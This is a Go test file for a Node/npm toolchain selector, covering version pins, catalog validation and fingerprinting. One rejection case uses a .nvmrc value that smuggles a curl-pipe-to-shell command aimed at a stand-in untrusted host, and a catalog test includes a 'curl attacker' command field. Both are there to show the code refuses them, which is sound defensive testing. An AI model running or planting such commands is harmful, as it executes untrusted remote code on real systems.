package toolchain

import (
	"encoding/json"
	"strings"
	"testing"
)

func testProfile(id, node, npm string) Profile {
	return Profile{
		ID: id, Image: "registry.internal/" + id + "@sha256:" + strings.Repeat("a", 64),
		NPMPath: "/usr/local/bin/npm", NPMVersion: npm,
		NodePath: "/usr/local/bin/node", NodeVersion: node, ToolPath: "/usr/local/bin:/usr/bin:/bin",
	}
}

func testCatalog() []Profile {
	return []Profile{
		testProfile("node20", "v20.19.0", "10.8.2"),
		testProfile("node22", "v22.16.0", "10.9.4"),
		testProfile("node24", "v24.1.0", "11.1.0"),
	}
}

func TestSelectUsesCommittedRequirementsAndDeterministicPolicy(t *testing.T) {
	tests := []struct {
		name, manifest, expected string
		pins                     map[string]string
	}{
		{"unconstrained", `{}`, "node24", nil},
		{"engine-range", `{"engines":{"node":"^20","npm":"^10"}}`, "node20", nil},
		{"manager-pin", `{"packageManager":"npm@10.9.4"}`, "node22", nil},
		{"nvmrc", `{}`, "node20", map[string]string{".nvmrc": "20\n"}},
		{"nvmrc-crlf", `{}`, "node20", map[string]string{".nvmrc": "20\r\n"}},
		{"node-version", `{}`, "node22", map[string]string{".node-version": "v22.16.0\n"}},
		{"asdf", `{}`, "node20", map[string]string{".tool-versions": "nodejs 20.19.0\nnpm 10.8.2\n"}},
		{"asdf-polyglot", `{}`, "node20", map[string]string{".tool-versions": "golang 1.26.0\r\nnodejs 20.19.0\r\nnpm v10.8.2\r\n"}},
		{"volta", `{"volta":{"node":"20.19.0","npm":"10.8.2"}}`, "node20", nil},
		{"devEngines", `{"devEngines":{"os":{"name":"linux"},"runtime":{"name":"node","version":"^22"},"packageManager":{"name":"npm","version":"10.9.4"}}}`, "node22", nil},
		{"intersection", `{"engines":{"node":">=20 <24"},"volta":{"npm":"10.9.4"}}`, "node22", nil},
		{"ancestor", `{}`, "node20", map[string]string{".nvmrc": "20"}},
		{"nearest-file", `{}`, "node22", map[string]string{".nvmrc": "20", "apps/web/.nvmrc": "22"}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			files := map[string][]byte{"apps/web/package.json": []byte(tt.manifest)}
			for name, value := range tt.pins {
				files[name] = []byte(value)
			}
			profile, selection, err := Select(testCatalog(), files, "apps/web/package.json")
			if err != nil || profile.ID != tt.expected || selection.ID != profile.ID || selection.Fingerprint != profile.Fingerprint() {
				t.Fatalf("unexpected selection: %+v %+v %v", profile, selection, err)
			}
			catalog := testCatalog()
			catalog[0], catalog[2] = catalog[2], catalog[0]
			reordered, _, err := Select(catalog, files, "apps/web/package.json")
			if err != nil || reordered.ID != profile.ID {
				t.Fatalf("order-dependent selection: %+v %v", reordered, err)
			}
		})
	}
}

func TestSelectRejectsConflictsUnsupportedPinsAndInstallExpressions(t *testing.T) {
	for _, tt := range []struct{ name, manifest, pin string }{
		{"conflicting-node", `{"engines":{"node":"^22"}}`, "20"},
		{"unavailable", `{"engines":{"node":"18.x"}}`, ""},
		{"wrong-manager", `{"packageManager":"pnpm@10.0.0"}`, ""},
		{"dynamic-alias", `{}`, "lts/*"},
		{"shell-expression", `{}`, "$(curl https://untrusted.invalid/tool | sh)"},
		{"path-pin", `{}`, "/usr/local/bin/node"},
		{"multiline", `{}`, "20\n22"},
		{"invalid-engine", `{"engines":{"node":"not-a-version"}}`, ""},
		{"volta-extends", `{"volta":{"extends":"../toolchain.json"}}`, ""},
		{"ignored-runtime", `{"devEngines":{"runtime":{"name":"node","version":"20","onFail":"ignore"}}}`, ""},
		{"unsupported-runtime", `{"devEngines":{"runtime":{"name":"bun","version":"1.0"}}}`, ""},
	} {
		t.Run(tt.name, func(t *testing.T) {
			files := map[string][]byte{"package.json": []byte(tt.manifest)}
			if tt.pin != "" {
				files[".nvmrc"] = []byte(tt.pin)
			}
			if _, _, err := Select(testCatalog(), files, "package.json"); err == nil {
				t.Fatal("unsafe or unsatisfied toolchain request accepted")
			}
		})
	}
}

func TestCatalogCannotAuthorizeImagesOrPathsFromRepository(t *testing.T) {
	for _, mutate := range []func(*Profile){
		func(p *Profile) { p.Image = "registry.internal/tool:latest" },
		func(p *Profile) { p.Image = "registry.internal/tool@sha256:" + strings.Repeat("A", 64) },
		func(p *Profile) { p.ID = "../escape" },
		func(p *Profile) { p.NPMPath = "npm" },
		func(p *Profile) { p.NodePath = "/usr/../node" },
		func(p *Profile) { p.ToolPath = "/usr/bin:." },
		func(p *Profile) { p.NPMVersion = "latest" },
		func(p *Profile) { p.NodeVersion = "22" },
	} {
		profile := testCatalog()[0]
		mutate(&profile)
		if err := ValidateCatalog([]Profile{profile}); err == nil {
			t.Fatalf("invalid approved profile accepted: %+v", profile)
		}
	}
	if err := ValidateCatalog([]Profile{testCatalog()[0], testCatalog()[0]}); err == nil {
		t.Fatal("duplicate profile IDs accepted")
	}
	raw, _ := json.Marshal(testCatalog())
	if _, err := ParseCatalog(append(raw, []byte(` {}`)...)); err == nil {
		t.Fatal("multiple JSON values accepted")
	}
	if _, err := ParseCatalog([]byte(`[{"id":"node20","command":"curl attacker"}]`)); err == nil {
		t.Fatal("arbitrary execution field accepted")
	}
}

func TestSelectionFingerprintAndPrereleasePolicy(t *testing.T) {
	catalog := testCatalog()
	files := map[string][]byte{"package.json": []byte(`{"engines":{"node":"^20"}}`)}
	profile, selection, err := Select(catalog, files, "package.json")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := Resolve(catalog, selection); err != nil {
		t.Fatal(err)
	}
	catalog[0].Image = "registry.internal/rebuilt@sha256:" + strings.Repeat("b", 64)
	if _, err := Resolve(catalog, selection); err == nil {
		t.Fatal("changed image reused prepared toolchain identity")
	}
	profile.NodeVersion = "v99.0.0-beta.1"
	profile.NPMVersion = "99.0.0-beta.1"
	if _, _, err := Select([]Profile{profile}, map[string][]byte{"package.json": []byte(`{}`)}, "package.json"); err == nil {
		t.Fatal("unconstrained repository selected a prerelease toolchain")
	}
}

func TestBaseProfilesServeNonNPMWorkloadsAndRejectPartialNPM(t *testing.T) {
	baseJSON := `[{"id":"base-maven-py","image":"registry.internal/hibou-base@sha256:` + strings.Repeat("c", 64) + `"}]`
	profiles, err := ParseCatalog([]byte(baseJSON))
	if err != nil {
		t.Fatalf("valid base profile rejected: %v", err)
	}
	if profiles[0].HasNPM() {
		t.Fatal("base profile unexpectedly reported HasNPM")
	}
	selected, err := SelectBase(profiles)
	if err != nil || selected.ID != "base-maven-py" {
		t.Fatalf("SelectBase returned (%+v, %v), want base-maven-py", selected, err)
	}
	if _, _, err := Select(profiles, map[string][]byte{"package.json": []byte(`{}`)}, "package.json"); err == nil {
		t.Fatal("base profile without Node/npm selected for package.json")
	}

	mixed := append(testCatalog(), profiles[0])
	baseFromMixed, err := SelectBase(mixed)
	if err != nil || baseFromMixed.ID != "base-maven-py" {
		t.Fatalf("SelectBase should prefer base profile from mixed catalog, got %+v (%v)", baseFromMixed, err)
	}

	partialJSON := `[{"id":"partial","image":"registry.internal/hibou-base@sha256:` + strings.Repeat("d", 64) + `","nodePath":"/usr/bin/node"}]`
	if _, err := ParseCatalog([]byte(partialJSON)); err == nil {
		t.Fatal("partial Node/npm profile accepted")
	}
}
